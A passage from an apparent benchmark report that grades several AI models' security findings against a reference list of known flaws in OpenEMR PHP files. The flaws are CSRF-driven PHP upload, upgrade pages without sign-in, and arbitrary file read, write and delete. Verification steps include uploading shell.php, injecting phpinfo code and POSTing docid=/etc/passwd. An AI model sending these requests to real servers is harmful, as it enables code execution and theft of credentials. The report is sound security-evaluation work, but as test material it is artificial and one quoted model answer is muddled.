The whitelist check at lines 37-41 only validates `$_REQUEST['form_filename']`, but the file contents saved here are arbitrary POST data written to PHP files like `config.php`, `statement.inc.php`, and `LBF/*.plugin.php` (see the `$my_files` array at lines 21-28). An admin-level user (or anyone who can CSRF this form — see the CSRF finding below) can inject PHP code into `config.php` or a plugin file, which is then executed on any subsequent page load, giving full remote code execution. While the page is restricted to `admin/super`, writing executable PHP from a web form is a code-injection vector that also bypasses the intent of the "sanity check to prevent evildoing" comment. Verify by editing `config.php` through this page with content like `<?php phpinfo();` and loading any page.
```

## 78. 7.1: Forged request leading to file upload and code execution

- File: `interface/super/manage_site_files.php`
- The list says: A forged request makes a signed-in administrator upload a PHP file (form_image and form_dest_filename).
- The report gives: lines none; inputs form_image, form_dest_filename, form_filename, form_filedata

**r1:ds:** SAME INPUT. line 62

```
unvalidated file type on image upload File path, include, upload or download if (is_uploaded_file($_FILES['form_image']['tmp_name']) && $_FILES['form_image']['size']) { The image upload only applies `basename` to the destination and only checks MIME when the `secure_upload` option is on, so otherwise arbitrary content (e.g. a PHP file) can be saved into the site images directory; reachable only by an admin, so impact is limited.
```

**r1:glm:** SAME INPUT. line 84

```
Unrestricted file type upload to site directory File path, include, upload or download if (!move_uploaded_file($_FILES['form_image']['tmp_name'], $imagepath)) { the image destination name only passes through basename(); extension and content are never checked and the secure_upload MIME whitelist is not applied here, so a file named evil.php can be stored under the site images directory and may execute if the server serves/interprets it.
```

**deepseek-t1:** SAME INPUT. B1095-P1-R1, line 68

```
security $form_dest_filename = basename($form_dest_filename);
The basename() function prevents path traversal, but the file extension is not restricted. An attacker could upload a file with an executable extension like .php or .phtml to the images directory. If the web server executes PHP files in that directory, this could lead to remote code execution. To check, attempt to upload a .php file and see if it can be accessed and executed.
```

**glm:** SAME INPUT. B1095-P1-R1, line 62-87

```
security ```
if (is_uploaded_file($_FILES['form_image']['tmp_name']) && $_FILES['form_image']['size']) {
    $form_dest_filename = $_POST['form_dest_filename'];
```
Image upload accepts any file type and any extension: no MIME/extension validation, no enforcement of the `secure_upload` whitelist (which is only used for the separate list-management UI at lines 143-196, not for these uploads). An admin (or CSRF attacker, since there is no token) can upload a .php file into the site's images directory, which is web-accessible, yielding remote code execution. Check by uploading a file named shell.php via the image field and requesting it from /sites/<site>/images/shell.php.
```

**deepseek-t1-asks1:** SAME INPUT. B1259-P1-R1, line 53-57

```
security ```
file_put_contents($filepath, str_replace(
    "\r\n",
    "\n",
    $_POST['form_filedata']
));
```
The content being written to `$filepath` is not sanitized, allowing an authenticated administrator to write arbitrary content to files that are editable (such as `statement.inc.php`), which could lead to remote code execution if they inject PHP code. An attacker with admin privileges could upload malicious PHP code that executes when the file is included. A developer should restrict the type of content allowed or ensure that only safe content is written to these files.
```

**glm-asks1:** SAME INPUT. B1259-P1-R1, line 62-87

```
security ```php
    if (is_uploaded_file($_FILES['form_image']['tmp_name']) && $_FILES['form_image']['size']) {
```
Image uploads are written to `$OE_SITE_DIR/images` with no validation of file type or content (no MIME check, no extension check, no `getimagesize`). A file named e.g. `shell.php` or `shell.phtml` is accepted as-is; if the web server maps the site directory to PHP execution (OpenEMR sites typically do), this yields direct remote code execution. The `secure_upload` MIME whitelist feature (lines 143-196) is not applied to this upload path. Verify by uploading a file named `test.php` containing PHP code via the "Upload Image" form and requesting it from the site's images URL.
```

## 79. 8.0: Administrative action without sign-in

- File: `ippf_upgrade.php`
- The list says: Anyone can open these upgrade pages and run them.

**r1:ds:** found (file + kind). line 12

```
missing authentication Missing sign-in or permission check $ignoreAuth = true; // no login required This upgrade page runs destructive state-changing SQL (`ALTER TABLE ... CONVERT TO CHARACTER SET utf8` and inserts of visit forms) with no login or authorization check, so anyone who can reach the URL triggers the conversion and writes.
```

**r1:glm:** found (file + kind). line 12

```
missing authentication on state-changing script Missing sign-in or permission check $ignoreAuth = true; // no login required The script disables the login check before including globals.php, so anyone who can reach ippf_upgrade.php can run it. It then rewrites the whole database (ALTER TABLE on every table, ALTER DATABASE, inserts visit forms) with no sign-in or authorization.
```

**deepseek-t1:** found (file + kind). B1109-P1-R1, line 12

```
security $ignoreAuth = true; // no login required

This code explicitly disables authentication for the entire upgrade script. Any unauthenticated user can access this page and trigger database conversion operations, including ALTER TABLE statements that modify the database schema. This could lead to unauthorized database modifications, data corruption, or denial of service. The script is accessible via HTTP and performs destructive database operations without any authentication or CSRF protection. A developer should verify that this file is protected by other means (e.g., .htaccess restrictions) or implement proper authentication and CSRF tokens before allowing access.
```

**glm:** found (file + kind). B1109-P1-R1, line 12-14

```
security $ignoreAuth = true; // no login required
require_once('interface/globals.php');
This one-off upgrade script disables authentication entirely ($ignoreAuth = true) and is reachable as a web page (it renders an HTML form with a submit button). Anyone who can reach the URL can run it, which performs destructive, unrequested database-wide changes: converting the whole database to UTF-8 and mass-inserting visit forms. It also leaks patient data in its output (see other findings). It should be run only from the command line or protected by an admin-only authentication check. A developer can confirm by loading the script URL in a browser while logged out and seeing the "Convert Database" form.
```

**deepseek-t1-asks1:** found (file + kind). B1348-P1-R1, line 12

```
security ```php
$ignoreAuth = true; // no login required
```
This script is publicly accessible without authentication. It performs database schema changes (converting to UTF-8) and data migration. Any unauthenticated user can trigger a database altering operation by POSTing to this endpoint. This is a critical security flaw - the script should require authentication before allowing execution.
```

**glm-asks1:** found (file + kind). B1348-P1-R1, line 12

```
security $ignoreAuth = true; // no login required
This upgrade script disables authentication entirely, so anyone who can reach the URL can run it unauthenticated. It performs destructive, irreversible database-wide changes (converting every table to UTF-8, altering the database charset) and mass-inserts visit forms. An attacker or even an accidental visitor hitting the submit button could corrupt or mutate a production medical database with no access control or CSRF token on the form at lines 175-177. A developer can check by loading the page in a logged-out/incognito browser session and confirming the form renders and submits without any login prompt.
```

## 80. 8.0: Administrative action without sign-in

- File: `sql_upgrade.php`
- The list says: Anyone can open these upgrade pages and run them.

**r1:ds:** found (file + kind). line 26

```
missing authorization Missing sign-in or permission check $ignoreAuth = true; // no login required This page performs a state-changing database upgrade (runs upstream SQL files, inserts globals, updates version indicators) yet sets `$ignoreAuth = true`, so anyone who can reach it can mutate the DB with no authentication.
```

**r1:glm:** found (file + kind). line 26

```
missing authentication on state-changing page Missing sign-in or permission check $ignoreAuth = true; // no login required This page runs database upgrade scripts (line 91), the ACL upgrade (line 122), inserts globals and rewrites the version record, but sets $ignoreAuth so globals.php skips all sign-in checks. Anyone who can reach the URL can perform the whole upgrade unauthenticated.
```

**deepseek-t1:** found (file + kind). B2655-P1-R1, line 26

```
security ```
$ignoreAuth = true; // no login required
```
Same issue as above - the upgrade script is accessible without authentication, allowing anyone with web access to potentially modify the database.
```

**glm:** found (file + kind). B2655-P1-R1, line 83-91

```
security ```
if (!empty($_POST['form_submit'])) {
    $form_old_version = $_POST['form_old_version'];

    foreach ($versions as $version => $filename) {
        if (strcmp($version, $form_old_version) < 0) {
            continue;
        }

        upgradeFromSqlFile($filename);
```
`$_POST['form_old_version']` is used directly without validation, and combined with `$ignoreAuth = true` (line 26) this lets an unauthenticated user trigger the database upgrade path. While `$form_old_version` is only compared against a fixed `$versions` list (limiting direct injection), the endpoint itself allows anyone to run schema-altering SQL files, the `patch.sql` processing, and global-configuration INSERTs against the production database. A developer can confirm by POSTing `form_submit=1&form_old_version=5.0.0` to `sql_upgrade.php` without any session cookie and seeing the upgrade execute.
```

**deepseek-t1-asks1:** found (file + kind). B2362-P1-R1, line 84

```
security ```php
$form_old_version = $_POST['form_old_version'];
```
`$form_old_version` is taken directly from user POST data without validation or sanitization. It is then used in `strcmp($version, $form_old_version) < 0` on line 87. While this doesn't directly cause SQL injection, it could be used to manipulate the upgrade flow (e.g., selecting different upgrade scripts) and potentially cause unintended database modifications. Additionally, the value is echoed back? No, but it's still unsanitized user input in an authentication-free context (line 26: `$ignoreAuth = true`).
```

**glm-asks1:** found (file + kind). B2362-P1-R1, line 26

```
security $ignoreAuth = true; // no login required

This flag disables authentication for the entire script (it is honored by interface/globals.php, which is not provided). Combined with the fact that the script performs destructive database upgrades and writes to the globals table, any unauthenticated visitor who can reach sql_upgrade.php can trigger a full database "upgrade" run, potentially corrupting or wiping data, or injecting values into the globals table. There is no check for an install-lock file, admin session, or one-time token. A developer can verify by loading sql_upgrade.php in a browser while logged out and observing that the form renders and submits without any login prompt.
```

## 81. 9.1: Arbitrary file write

- File: `portal/import_template.php`
- The list says: mode=save with docid and content writes any file.
- The report gives: lines 30-33; inputs docid, content

**r1:ds:** SAME PLACE. line 31

```
arbitrary file write (webshell) File path, include, upload or download     file_put_contents($_POST['docid'], $_POST['content']); `docid` and `content` are fully attacker-controlled POST values written to any filesystem path the PHP user can write, so a request can write an arbitrary PHP file (e.g. into a web-accessible dir) and execute it.
```

**r1:glm:** SAME PLACE. line 31

```
Arbitrary file write from request input File path, include, upload or download     file_put_contents($_POST['docid'], $_POST['content']); `docid` is a raw POST path with no validation or directory restriction, so a POST with mode=save writes attacker-controlled content to any file the web server user can touch, including PHP files and configuration.
```

**deepseek-t1:** SAME PLACE. B2414-P1-R1, line 27-35

```
security ```php
if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
    exit;
} else if ($_POST['mode'] == 'save') {
    file_put_contents($_POST['docid'], $_POST['content']);
    exit(true);
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
}
```

**What's wrong:** This code allows arbitrary file read, write, and delete operations. An attacker can specify any file path in the `docid` POST parameter, and the server will perform the operation on that file. This is a critical arbitrary file read/write/delete vulnerability.

**What could happen:** An attacker could:
- Read sensitive files (e.g., configuration files containing database credentials)
- Write malicious PHP files to the web server (leading to remote code execution)
- Delete critical application files (causing denial of service)

**How to check by hand:** Test with a `docid` pointing to a known sensitive file like `/etc/passwd` or a configuration file in the application's document root. Also check if there's any authentication/authorization check before these operations execute.

---
```

**glm:** SAME PLACE. B2414-P1-R1, line 27-35

```
security if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
    exit;
} else if ($_POST['mode'] == 'save') {
    file_put_contents($_POST['docid'], $_POST['content']);
    exit(true);
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
}
The `docid` POST parameter is used directly as a filesystem path for reading (`file_get_contents`), writing (`file_put_contents`), and deleting (`unlink`) files, with no sanitization, allowlist, or path traversal check. An attacker (or any authenticated user with portal access, if this page is reachable) can supply paths like `../../sqlconf.php` or `/etc/passwd` to read arbitrary server files, overwrite any file the web server user can write (e.g., PHP source files, leading to remote code execution), or delete critical files. There is also no visible authentication/authorization check in this file before these actions run. A developer can verify this by POSTing `mode=get&docid=../interface/globals.php` to this script and observing the file's contents echoed back.
```

**deepseek-t1-asks1:** SAME PLACE. B916-P1-R1, line 27-28

```
security ```php
if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
```
This code directly uses the `docid` POST parameter as a file path for `file_get_contents()`, with no validation or sanitization. An attacker can read arbitrary files on the server (e.g., `/etc/passwd`, database config files) by sending a request with `mode=get` and `docid=/etc/passwd`. This is a classic arbitrary file read vulnerability. The developer should validate that `docid` points to a file within an allowed directory, or use a whitelist approach.
```

**glm-asks1:** SAME PLACE. B916-P1-R1, line 33-35

```
security ```
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
```
`docid` is passed unvalidated to `unlink()`, allowing deletion of arbitrary files writable by the web server user (e.g. `config.php`, session files, or code files), which can break or take down the installation. No CSRF protection either. To verify: POST `mode=delete` with `docid` pointing to a scratch file outside the templates directory and confirm it is removed.
```

## 82. 9.2: Arbitrary file read

- File: `portal/import_template.php`
- The list says: mode=get with docid reads any file.
- The report gives: lines 27-29; inputs docid

**r1:ds:** SAME PLACE. line 31

```
arbitrary file write (webshell) File path, include, upload or download     file_put_contents($_POST['docid'], $_POST['content']); `docid` and `content` are fully attacker-controlled POST values written to any filesystem path the PHP user can write, so a request can write an arbitrary PHP file (e.g. into a web-accessible dir) and execute it.
```

**r1:glm:** SAME PLACE. line 31

```
Arbitrary file write from request input File path, include, upload or download     file_put_contents($_POST['docid'], $_POST['content']); `docid` is a raw POST path with no validation or directory restriction, so a POST with mode=save writes attacker-controlled content to any file the web server user can touch, including PHP files and configuration.
```

**deepseek-t1:** SAME PLACE. B2414-P1-R1, line 27-35

```
security ```php
if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
    exit;
} else if ($_POST['mode'] == 'save') {
    file_put_contents($_POST['docid'], $_POST['content']);
    exit(true);
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
}
```

**What's wrong:** This code allows arbitrary file read, write, and delete operations. An attacker can specify any file path in the `docid` POST parameter, and the server will perform the operation on that file. This is a critical arbitrary file read/write/delete vulnerability.

**What could happen:** An attacker could:
- Read sensitive files (e.g., configuration files containing database credentials)
- Write malicious PHP files to the web server (leading to remote code execution)
- Delete critical application files (causing denial of service)

**How to check by hand:** Test with a `docid` pointing to a known sensitive file like `/etc/passwd` or a configuration file in the application's document root. Also check if there's any authentication/authorization check before these operations execute.

---
```

**glm:** SAME PLACE. B2414-P1-R1, line 27-35

```
security if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
    exit;
} else if ($_POST['mode'] == 'save') {
    file_put_contents($_POST['docid'], $_POST['content']);
    exit(true);
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
}
The `docid` POST parameter is used directly as a filesystem path for reading (`file_get_contents`), writing (`file_put_contents`), and deleting (`unlink`) files, with no sanitization, allowlist, or path traversal check. An attacker (or any authenticated user with portal access, if this page is reachable) can supply paths like `../../sqlconf.php` or `/etc/passwd` to read arbitrary server files, overwrite any file the web server user can write (e.g., PHP source files, leading to remote code execution), or delete critical files. There is also no visible authentication/authorization check in this file before these actions run. A developer can verify this by POSTing `mode=get&docid=../interface/globals.php` to this script and observing the file's contents echoed back.
```

**deepseek-t1-asks1:** SAME PLACE. B916-P1-R1, line 27-28

```
security ```php
if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
```
This code directly uses the `docid` POST parameter as a file path for `file_get_contents()`, with no validation or sanitization. An attacker can read arbitrary files on the server (e.g., `/etc/passwd`, database config files) by sending a request with `mode=get` and `docid=/etc/passwd`. This is a classic arbitrary file read vulnerability. The developer should validate that `docid` points to a file within an allowed directory, or use a whitelist approach.
```

**glm-asks1:** SAME PLACE. B916-P1-R1, line 33-35

```
security ```
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
```
`docid` is passed unvalidated to `unlink()`, allowing deletion of arbitrary files writable by the web server user (e.g. `config.php`, session files, or code files), which can break or take down the installation. No CSRF protection either. To verify: POST `mode=delete` with `docid` pointing to a scratch file outside the templates directory and confirm it is removed.
```

## 83. 9.3: Arbitrary file delete

- File: `portal/import_template.php`
- The list says: mode=delete with docid deletes any file.
- The report gives: lines 27-33; inputs docid

**r1:ds:** SAME PLACE. line 31

```
arbitrary file write (webshell) File path, include, upload or download     file_put_contents($_POST['docid'], $_POST['content']); `docid` and `content` are fully attacker-controlled POST values written to any filesystem path the PHP user can write, so a request can write an arbitrary PHP file (e.g. into a web-accessible dir) and execute it.
```

**r1:glm:** SAME PLACE. line 31

```
Arbitrary file write from request input File path, include, upload or download     file_put_contents($_POST['docid'], $_POST['content']); `docid` is a raw POST path with no validation or directory restriction, so a POST with mode=save writes attacker-controlled content to any file the web server user can touch, including PHP files and configuration.
```

**deepseek-t1:** SAME PLACE. B2414-P1-R1, line 27-35

```
security ```php
if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
    exit;
} else if ($_POST['mode'] == 'save') {
    file_put_contents($_POST['docid'], $_POST['content']);
    exit(true);
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
}
```

**What's wrong:** This code allows arbitrary file read, write, and delete operations. An attacker can specify any file path in the `docid` POST parameter, and the server will perform the operation on that file. This is a critical arbitrary file read/write/delete vulnerability.

**What could happen:** An attacker could:
- Read sensitive files (e.g., configuration files containing database credentials)
- Write malicious PHP files to the web server (leading to remote code execution)
- Delete critical application files (causing denial of service)

**How to check by hand:** Test with a `docid` pointing to a known sensitive file like `/etc/passwd` or a configuration file in the application's document root. Also check if there's any authentication/authorization check before these operations execute.

---
```

**glm:** SAME PLACE. B2414-P1-R1, line 27-35

```
security if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
    exit;
} else if ($_POST['mode'] == 'save') {
    file_put_contents($_POST['docid'], $_POST['content']);
    exit(true);
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
}
The `docid` POST parameter is used directly as a filesystem path for reading (`file_get_contents`), writing (`file_put_contents`), and deleting (`unlink`) files, with no sanitization, allowlist, or path traversal check. An attacker (or any authenticated user with portal access, if this page is reachable) can supply paths like `../../sqlconf.php` or `/etc/passwd` to read arbitrary server files, overwrite any file the web server user can write (e.g., PHP source files, leading to remote code execution), or delete critical files. There is also no visible authentication/authorization check in this file before these actions run. A developer can verify this by POSTing `mode=get&docid=../interface/globals.php` to this script and observing the file's contents echoed back.
```

**deepseek-t1-asks1:** SAME PLACE. B916-P1-R1, line 27-28

```
security ```php
if ($_POST['mode'] == 'get') {
    echo file_get_contents($_POST['docid']);
```
This code directly uses the `docid` POST parameter as a file path for `file_get_contents()`, with no validation or sanitization. An attacker can read arbitrary files on the server (e.g., `/etc/passwd`, database config files) by sending a request with `mode=get` and `docid=/etc/passwd`. This is a classic arbitrary file read vulnerability. The developer should validate that `docid` points to a file within an allowed directory, or use a whitelist approach.
```

**glm-asks1:** SAME PLACE. B916-P1-R1, line 33-35

```
security ```
} else if ($_POST['mode'] == 'delete') {
    unlink($_POST['docid']);
    exit(true);
```
`docid` is passed unvalidated to `unlink()`, allowing deletion of arbitrary files writable by the web server user (e.g. `config.php`, session files, or code files), which can break or take down the installation. No CSRF protection either. To verify: POST `mode=delete` with `docid` pointing to a scratch file outside the templates directory and confirm it is removed.
```

